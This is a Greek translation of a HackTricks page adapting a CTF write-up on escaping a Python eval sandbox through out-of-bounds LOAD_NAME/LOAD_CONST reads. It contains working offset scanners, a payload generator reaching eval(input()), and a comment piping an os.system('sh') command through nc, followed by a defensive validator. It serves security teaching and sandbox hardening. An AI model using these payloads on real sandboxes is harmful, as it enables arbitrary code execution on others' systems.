# <span class="translation-source-anchor" id="load_name--load_const-opcode-oob-read"></span>Ανάγνωση εκτός ορίων (OOB) του opcode LOAD_NAME / LOAD_CONST

{{#include ../../../banners/hacktricks-training.md}}

Αυτή η σελίδα προσαρμόζει το αρχικό write-up της Splitline για το HITCON CTF 2022 «V O I D» και την αλυσίδα εκμετάλλευσης.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="tldr"></span>Σύνοψη <a href="#tldr-2" id="tldr-2"></a>

Ένας τελεστέος των `LOAD_NAME` ή `LOAD_CONST` μπορεί να διαβάσει εκτός μιας σκόπιμα συντομευμένης πλειάδας `co_names` ή `co_consts`. Σε αυτή την πρόκληση, χρησιμοποιούνται απρόσιτα εικονικά ονόματα μέχρι μια κοντινή καταχώριση να περιέχει ένα χρήσιμο γνώρισμα, όπως το `__getattribute__`.<sup>[[1]](#references)</sup>

Το υπόλοιπο payload επαναχρησιμοποιεί το όνομα που ανακτήθηκε για να δημιουργήσει διαφυγή από το sandbox.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="overview"></span>Επισκόπηση <a href="#overview-1" id="overview-1"></a>

Το περιτύλιγμα της πρόκλησης είναι σύντομο και μεταγλωττίζει μία έκφραση πριν την αξιολογήσει:<sup>[[1]](#references)</sup>

```python
source = input('>>> ')
if len(source) > 13337: exit(print(f"{'L':O<13337}NG"))
code = compile(source, '∅', 'eval').replace(co_consts=(), co_names=())
print(eval(code, {'__builtins__': {}}))
```

Η είσοδος μεταγλωττίζεται σε αντικείμενο κώδικα Python και, στη συνέχεια, το περιτύλιγμα αντικαθιστά τα `co_consts` και `co_names` με κενές πλειάδες πριν καλέσει την `eval`.<sup>[[1]](#references)[[5]](#references)</sup>

Κάθε εντολή που δημιουργείται και εξακολουθεί να κάνει ευρετήριο σε έναν από αυτούς τους πίνακες μπορεί να προκαλέσει κατάρρευση του διερμηνευτή ή να αποκαλύψει έναν δείκτη σε παρακείμενο αντικείμενο, ανάλογα με την έκδοση που έχει γίνει build.<sup>[[1]](#references)</sup>

### Ανάγνωση εκτός ορίων <a href="#out-of-bound-read" id="out-of-bound-read"></a>

Πώς συμβαίνει το σφάλμα τμηματοποίησης;

Για μια έκφραση λίστας όπως η `[a, b, c]`, ο μεταγλωττιστής εκπέμπει εντολές `LOAD_NAME` με διαδοχικούς τελεστέους:<sup>[[1]](#references)[[2]](#references)</sup>

```
  1           0 LOAD_NAME                0 (a)
              2 LOAD_NAME                1 (b)
              4 LOAD_NAME                2 (c)
              6 BUILD_LIST               3
              8 RETURN_VALUE
```

Αν το `co_names` αντικατασταθεί με το `()`, το bytecode εξακολουθεί να περιέχει `LOAD_NAME 2`· επομένως, μια μη ελεγμένη πρόσβαση στην πλειάδα μπορεί να ανακτήσει έναν δείκτη εκτός της πλειάδας αντί να εγείρει `IndexError`.<sup>[[1]](#references)[[3]](#references)</sup>

Τα `LOAD_NAME` και `LOAD_CONST` είναι οι βασικοί μηχανισμοί εδώ: οι ακέραιοι τελεστέοι τους επιλέγουν καταχωρίσεις στα `co_names` και `co_consts`, αντίστοιχα.<sup>[[1]](#references)[[2]](#references)</sup>

Κατά την αποστολή εντολών του CPython, το `LOAD_CONST` ανακτά την επιλεγμένη καταχώριση της πλειάδας και τη στοιβάζει· στις εκδόσεις release χρησιμοποιείται μη ελεγμένος προσπελαστής πλειάδας:<sup>[[3]](#references)</sup>

```c
case TARGET(LOAD_CONST): {
    PREDICTED(LOAD_CONST);
    PyObject *value = GETITEM(consts, oparg);
    Py_INCREF(value);
    PUSH(value);
    FAST_DISPATCH();
}
```

Δοκιμάστε αυξανόμενους τελεστέους του `LOAD_NAME` στον διερμηνευτή-στόχο για να χαρτογραφήσετε χρήσιμες καταχωρίσεις. Η Splitline εντόπισε χρήσιμες μετατοπίσεις πάνω από το 700 στο περιβάλλον της πρόκλησης, αλλά η διάταξη εξαρτάται από το build· ένας debugger μπορεί να βοηθήσει στην επιθεώρηση της γύρω μνήμης.<sup>[[1]](#references)</sup>

### Δημιουργία του exploit <a href="#generating-the-exploit" id="generating-the-exploit"></a>

Μόλις μια μετατόπιση αποδώσει ένα χρήσιμο όνομα, τοποθετήστε την αναζήτηση εκτός ορίων σε μια απρόσιτη έκφραση και αναφερθείτε στην ίδια θέση του `co_names` από μια προσβάσιμη πρόσβαση γνωρίσματος.<sup>[[1]](#references)</sup>

Για παράδειγμα, αν η μετατόπιση 5 αποδίδει το `__getattribute__`, διατηρήστε αυτό το όνομα στη θέση 5, ενώ ο κλάδος που δεν εκτελείται πραγματοποιεί την αναζήτηση:<sup>[[1]](#references)</sup>

```python
[a,b,c,d,e,__getattribute__] if [] else [
    [].__getattribute__
    # you can get the __getattribute__ method of list object now!
]
```

> Το κείμενο που ανακτάται δεν χρειάζεται να είναι το `__getattribute__`· οποιοδήποτε αναγνωριστικό εξυπηρετεί το payload μπορεί να καταλάβει αυτή τη θέση.<sup>[[1]](#references)</sup>

Ο μεταγλωττιστής επαναχρησιμοποιεί μια θέση του `co_names` για επαναλαμβανόμενες εμφανίσεις του ίδιου ονόματος, όπως δείχνει η αποσυναρμολόγηση:<sup>[[1]](#references)[[2]](#references)</sup>

```python
              0 BUILD_LIST               0
              2 POP_JUMP_IF_FALSE       20
        >>    4 LOAD_NAME                0 (a)
        >>    6 LOAD_NAME                1 (b)
        >>    8 LOAD_NAME                2 (c)
        >>   10 LOAD_NAME                3 (d)
        >>   12 LOAD_NAME                4 (e)
        >>   14 LOAD_NAME                5 (__getattribute__)
             16 BUILD_LIST               6
             18 RETURN_VALUE
             20 BUILD_LIST               0
        >>   22 LOAD_ATTR                5 (__getattribute__)
             24 BUILD_LIST               1
             26 RETURN_VALUE
```

Επειδή και το `LOAD_ATTR` επιλύει το όνομά του μέσω του `co_names`, ο προσβάσιμος κλάδος μπορεί να επαναχρησιμοποιήσει αυτή τη θέση· οι συσκευασμένοι τελεστέοι σε νεότερες εκδόσεις του CPython περιγράφονται στις σημειώσεις εκδόσεων παρακάτω.<sup>[[1]](#references)[[2]](#references)</sup>

Μικροί μη αρνητικοί ακέραιοι μπορούν να συντεθούν από λογικές εκφράσεις με τιμές Boolean, χωρίς σταθερές:<sup>[[1]](#references)</sup>

- 0: όχι \[\[]]
- 1: όχι \[]
- 2: (όχι \[]) + (όχι \[])
- ...

### <span class="translation-source-anchor" id="exploit-script"></span>Σενάριο εκμετάλλευσης <a href="#exploit-script-1" id="exploit-script-1"></a>

Η αρχική εκμετάλλευση χρησιμοποιούσε ονόματα αντί για σταθερές, ώστε να τηρεί το όριο μήκους της πρόκλησης.<sup>[[1]](#references)</sup>

Αυτό το βοηθητικό πρόγραμμα σαρώνει τις μετατοπίσεις πιθανών ονομάτων δημιουργώντας ένα αντικείμενο κώδικα με κενή πλειάδα `co_names`.<sup>[[1]](#references)</sup>

```python
from types import CodeType
from opcode import opmap
from sys import argv


class MockBuiltins(dict):
    def __getitem__(self, k):
        if type(k) == str:
            return k


if __name__ == '__main__':
    n = int(argv[1])

    code = [
        *([opmap['EXTENDED_ARG'], n // 256]
          if n // 256 != 0 else []),
        opmap['LOAD_NAME'], n % 256,
        opmap['RETURN_VALUE'], 0
    ]

    c = CodeType(
        0, 0, 0, 0, 0, 0,
        bytes(code),
        (), (), (), '<sandbox>', '<eval>', 0, b'', ()
    )

    ret = eval(c, {'__builtins__': MockBuiltins()})
    if ret:
        print(f'{n}: {ret}')

# for i in $(seq 0 10000); do python find.py $i ; done
```

Το παρακάτω πρόγραμμα δημιουργίας αντιστοιχίζει τις ανακτημένες μετατοπίσεις σε ονόματα και παράγει το ωφέλιμο φορτίο σε επίπεδο πηγαίου κώδικα.<sup>[[1]](#references)</sup>

```python
import sys
import unicodedata


class Generator:
    # get numner
    def __call__(self, num):
        if num == 0:
            return '(not[[]])'
        return '(' + ('(not[])+' * num)[:-1] + ')'

    # get string
    def __getattribute__(self, name):
        try:
            offset = None.__dir__().index(name)
            return f'keys[{self(offset)}]'
        except ValueError:
            offset = None.__class__.__dir__(None.__class__).index(name)
            return f'keys2[{self(offset)}]'


_ = Generator()

names = []
chr_code = 0
for x in range(4700):
    while True:
        chr_code += 1
        char = unicodedata.normalize('NFKC', chr(chr_code))
        if char.isidentifier() and char not in names:
            names.append(char)
            break

offsets = {
    "__delitem__": 2800,
    "__getattribute__": 2850,
    '__dir__': 4693,
    '__repr__': 2128,
}

variables = ('keys', 'keys2', 'None_', 'NoneType',
             'm_repr', 'globals', 'builtins',)

for name, offset in offsets.items():
    names[offset] = name

for i, var in enumerate(variables):
    assert var not in offsets
    names[792 + i] = var


source = f'''[
({",".join(names)}) if [] else [],
None_ := [[]].__delitem__({_(0)}),
keys := None_.__dir__(),
NoneType := None_.__getattribute__({_.__class__}),
keys2 := NoneType.__dir__(NoneType),
get := NoneType.__getattribute__,
m_repr := get(
    get(get([],{_.__class__}),{_.__base__}),
    {_.__subclasses__}
)()[-{_(2)}].__repr__,
globals := get(m_repr, m_repr.__dir__()[{_(6)}]),
builtins := globals[[*globals][{_(7)}]],
builtins[[*builtins][{_(19)}]](
    builtins[[*builtins][{_(28)}]](), builtins
)
]'''.strip().replace('\n', '').replace(' ', '')

print(f"{len(source) = }", file=sys.stderr)
print(source)

# (python exp.py; echo '__import__("os").system("sh")'; cat -) | nc challenge.server port
12345678910111213141516171819202122232425262728293031323334353637383940414243444546474849505152535455565758596061626364656667686970717273
```

Σε γενικές γραμμές, το παραγόμενο ωφέλιμο φορτίο αποκτά τα καθολικά μιας συνάρτησης, ανακτά τα `builtins` και καλεί το `eval(input())`.<sup>[[1]](#references)</sup>

```python
getattr = (None).__getattribute__('__class__').__getattribute__
builtins = getattr(
  getattr(
    getattr(
      [].__getattribute__('__class__'),
    '__base__'),
  '__subclasses__'
  )()[-2],
'__repr__').__getattribute__('__globals__')['builtins']
builtins['eval'](builtins['input']())
```

---

### <span class="translation-source-anchor" id="version-notes-and-affected-opcodes-python-311313"></span>Σημειώσεις εκδόσεων και επηρεαζόμενοι κωδικοί λειτουργίας (Python 3.11–3.13)

- Στις CPython 3.11–3.13, οι εντολές εξακολουθούν να χρησιμοποιούν ακέραια ορίσματα για να δεικτοδοτούν τους πίνακες σταθερών και ονομάτων του αντικειμένου κώδικα. Αν κάποια από τις δύο πλειάδες είναι μικρότερη από έναν αναφερόμενο δείκτη, μια μη ελεγμένη πρόσβαση μπορεί να διαβάσει έναν παρακείμενο δείκτη αντικειμένου και να προκαλέσει κατάρρευση ή να λειτουργήσει πάνω σε αυτόν· η ακριβής συμπεριφορά εξαρτάται από την έκδοση του διερμηνευτή.<sup>[[2]](#references)[[3]](#references)</sup>
  - Τα `LOAD_CONST consti` και (από την 3.12) `RETURN_CONST consti` διαβάζουν το `co_consts[consti]`.<sup>[[2]](#references)</sup>
  - Οι άμεσοι χρήστες του πίνακα ονομάτων περιλαμβάνουν τα `LOAD_NAME`, `STORE_NAME`, `DELETE_NAME`, `STORE_GLOBAL`, `DELETE_GLOBAL`, `IMPORT_NAME`, `IMPORT_FROM`, `STORE_ATTR`, `DELETE_ATTR`, και (από την 3.12) το `LOAD_FROM_DICT_OR_GLOBALS`.<sup>[[2]](#references)</sup>
  - Τα `LOAD_GLOBAL namei` και `LOAD_ATTR namei` χρησιμοποιούν `co_names[namei >> 1]`· το χαμηλότερο bit ελέγχει την τεκμηριωμένη συμπεριφορά NULL/μεθόδου. (Από την 3.12) το `LOAD_SUPER_ATTR namei` χρησιμοποιεί `co_names[namei >> 2]` και κωδικοποιεί δύο σημαίες στα χαμηλότερα bit του.<sup>[[2]](#references)</sup>
- Η Python 3.11 και νεότερες εκδόσεις εισήγαγαν προσαρμοστικές/ενσωματωμένες κρυφές μνήμες που προσθέτουν κρυφές εγγραφές `CACHE` ανάμεσα στις εντολές. Ο χειροποίητος bytecode πρέπει να λαμβάνει υπόψη αυτές τις εγγραφές κατά τη δημιουργία του `co_code`.<sup>[[2]](#references)</sup>

Πρακτική συνέπεια: η διάταξη του bytecode και οι ανακτημένες μετατοπίσεις εξαρτώνται από την έκδοση και την κατασκευή. Δοκιμάστε την τεχνική και κάθε παραγόμενο ωφέλιμο φορτίο στην έκδοση CPython-στόχο προτού βασιστείτε σε αυτά.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="quick-scanner-for-useful-oob-indexes-311312-compatible"></span>Γρήγορος σαρωτής για χρήσιμους δείκτες OOB (συμβατός με 3.11+/3.12+)

Αν προτιμάτε να αναζητάτε απευθείας ενδιαφέροντα αντικείμενα από bytecode αντί από πηγαίο κώδικα υψηλού επιπέδου, μπορείτε να δημιουργείτε ελάχιστα αντικείμενα κώδικα και να δοκιμάζετε εξαντλητικά τους δείκτες. Το παρακάτω βοηθητικό πρόγραμμα εισάγει ενσωματωμένες κρυφές μνήμες σύμφωνα με τα μεταδεδομένα `dis` του διερμηνευτή-στόχου.<sup>[[2]](#references)</sup>

```python
import dis, types

def assemble(ops):
    # ops: list of (opname, arg) pairs
    cache = bytes([dis.opmap.get("CACHE", 0), 0])
    out = bytearray()
    for op, arg in ops:
        opc = dis.opmap[op]
        out += bytes([opc, arg])
        # Python >=3.11 inserts per-opcode inline cache entries
        ncache = getattr(dis, "_inline_cache_entries", {}).get(opc, 0)
        out += cache * ncache
    return bytes(out)

# Reuse an existing function's code layout to simplify CodeType construction
base = (lambda: None).__code__

# Example: probe co_consts[i] with LOAD_CONST i and return it
# co_consts/co_names are intentionally empty so LOAD_* goes OOB

def probe_const(i):
    code = assemble([
        ("RESUME", 0),          # 3.11+
        ("LOAD_CONST", i),
        ("RETURN_VALUE", 0),
    ])
    c = base.replace(co_code=code, co_consts=(), co_names=())
    try:
        return eval(c)
    except Exception:
        return None

for idx in range(0, 300):
    obj = probe_const(idx)
    if obj is not None:
        print(idx, type(obj), repr(obj)[:80])
```

Σημειώσεις
- Για να αναζητήσετε ονόματα, αντικαταστήστε το `LOAD_CONST` με `LOAD_NAME`/`LOAD_GLOBAL`/`LOAD_ATTR` και προσαρμόστε τη χρήση της στοίβας και το κωδικοποιημένο όρισμα για τον κωδικό λειτουργίας-στόχο.<sup>[[2]](#references)</sup>
- Χρησιμοποιήστε το `EXTENDED_ARG` ή πολλαπλά byte του `arg` για να φτάσετε σε δείκτες >255, αν χρειάζεται. Αυτό το βοηθητικό πρόγραμμα παράγει μόνο το χαμηλότερο byte του τελεστή, επομένως οι μεγαλύτεροι δείκτες απαιτούν κατασκευή ακατέργαστων byte ή πολλαπλές φορτώσεις.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="minimal-bytecode-only-rce-pattern-co_consts-oob--builtins--evalinput"></span>Ελάχιστο μοτίβο RCE αποκλειστικά με bytecode (OOB στο co_consts → builtins → eval/input)

Μόλις εντοπίσετε έναν δείκτη `co_consts` που αντιστοιχεί στη μονάδα builtins, μπορείτε να ανακατασκευάσετε το `eval(input())` χωρίς `co_names`, χειριζόμενοι τη στοίβα. Το υλικό του επίσημου CTF B01lers 2024 `awpcode` τεκμηριώνει το ίδιο μοτίβο ανάγνωσης OOB.<sup>[[4]](#references)</sup>

```python
# Build co_code that:
# 1) LOAD_CONST <builtins_idx> → push builtins module
# 2) Use stack shuffles and BUILD_TUPLE/UNPACK_EX to peel strings like 'input'/'eval'
#    out of objects living nearby in memory (e.g., from method tables),
# 3) BINARY_SUBSCR to do builtins["input"] / builtins["eval"], CALL each, and RETURN_VALUE
# This pattern is the same idea as the high-level exploit above, but expressed in raw bytecode.
```

Αυτή η προσέγγιση που χρησιμοποιεί μόνο τη στοίβα είναι χρήσιμη όταν μια πρόκληση σάς δίνει άμεσο έλεγχο στο `co_code`, ενώ επιβάλλει `co_consts=()` και `co_names=()`· αποφεύγει τεχνάσματα σε επίπεδο πηγαίου κώδικα και μπορεί να κρατήσει μικρό το ωφέλιμο φορτίο, χρησιμοποιώντας λειτουργίες στοίβας bytecode και κατασκευαστές πλειάδων.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="defensive-checks-and-mitigations-for-sandboxes"></span>Αμυντικοί έλεγχοι και μέτρα μετριασμού για sandboxes

Αν γράφετε ένα sandbox Python που μεταγλωττίζει ή αξιολογεί μη έμπιστο κώδικα, μην βασίζεστε στην CPython για να ελέγχει τα όρια των δεικτών πλειάδων που χρησιμοποιούνται από bytecode. Επικυρώστε τα αντικείμενα κώδικα πριν από την εκτέλεσή τους.<sup>[[2]](#references)[[3]](#references)</sup>

Πρακτικός επικυρωτής (απορρίπτει πρόσβαση εκτός ορίων σε co_consts/co_names).<sup>[[2]](#references)</sup>

```python
import dis

def max_name_index(code):
    max_idx = -1
    direct_name_ops = {
        "LOAD_NAME", "STORE_NAME", "DELETE_NAME", "STORE_GLOBAL", "DELETE_GLOBAL",
        "IMPORT_NAME", "IMPORT_FROM", "STORE_ATTR", "DELETE_ATTR",
        "LOAD_FROM_DICT_OR_GLOBALS",
    }
    for ins in dis.get_instructions(code):
        if ins.opname in direct_name_ops | {"LOAD_ATTR", "LOAD_GLOBAL", "LOAD_SUPER_ATTR"}:
            namei = ins.arg or 0
            # 3.11+: LOAD_ATTR/LOAD_GLOBAL pack one flag; LOAD_SUPER_ATTR packs two.
            if ins.opname in {"LOAD_ATTR", "LOAD_GLOBAL"}:
                namei >>= 1
            elif ins.opname == "LOAD_SUPER_ATTR":
                namei >>= 2
            max_idx = max(max_idx, namei)
    return max_idx

def max_const_index(code):
    return max([ins.arg for ins in dis.get_instructions(code)
                if ins.opname in {"LOAD_CONST", "RETURN_CONST"}] + [-1])

def validate_code_object(code: type((lambda:0).__code__)):
    if max_const_index(code) >= len(code.co_consts):
        raise ValueError("Bytecode refers to const index beyond co_consts length")
    if max_name_index(code) >= len(code.co_names):
        raise ValueError("Bytecode refers to name index beyond co_names length")

# Example use in a sandbox:
# src = input(); c = compile(src, '<sandbox>', 'exec')
# c = c.replace(co_consts=(), co_names=())       # if you really need this, validate first
# validate_code_object(c)
# eval(c, {'__builtins__': {}})
```

Πρόσθετες ιδέες για μέτρα μετριασμού
- Μην επιτρέπετε αυθαίρετη χρήση του `CodeType.replace(...)` σε μη έμπιστη είσοδο ή προσθέστε αυστηρούς δομικούς ελέγχους στο αντικείμενο κώδικα που προκύπτει.
- Εξετάστε το ενδεχόμενο να εκτελείτε μη έμπιστο κώδικα σε ξεχωριστή διεργασία με sandboxing σε επίπεδο λειτουργικού συστήματος (seccomp, job objects, containers), αντί να βασίζεστε στη σημασιολογία της CPython.

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Το writeup του Splitline για το HITCON CTF 2022 «V O I D» (η προέλευση αυτής της τεχνικής και η αλυσίδα εκμετάλλευσης σε υψηλό επίπεδο)](https://blog.splitline.tw/hitcon-ctf-2022/)
- [2] [Τεκμηρίωση του Python 3.13 για το `dis` (δείκτες bytecode, συσκευασμένα ορίσματα ονομάτων και inline caches)](https://docs.python.org/3.13/library/dis.html)
- [3] [Μακροεντολές πρόσβασης σε πλειάδες της CPython 3.13.5 (`GETITEM`)](https://github.com/python/cpython/blob/v3.13.5/Python/ceval_macros.h#L133-L143)
- [4] [Το writeup της πρόκλησης `awpcode` του B01lers CTF 2024 (CygnusX)](https://github.com/b01lers/b01lers-ctf-2024-public/tree/main/misc/awpcode)
- [5] [Python C API: Αντικείμενα κώδικα](https://docs.python.org/3/c-api/code.html)

{{#include ../../../banners/hacktricks-training.md}}
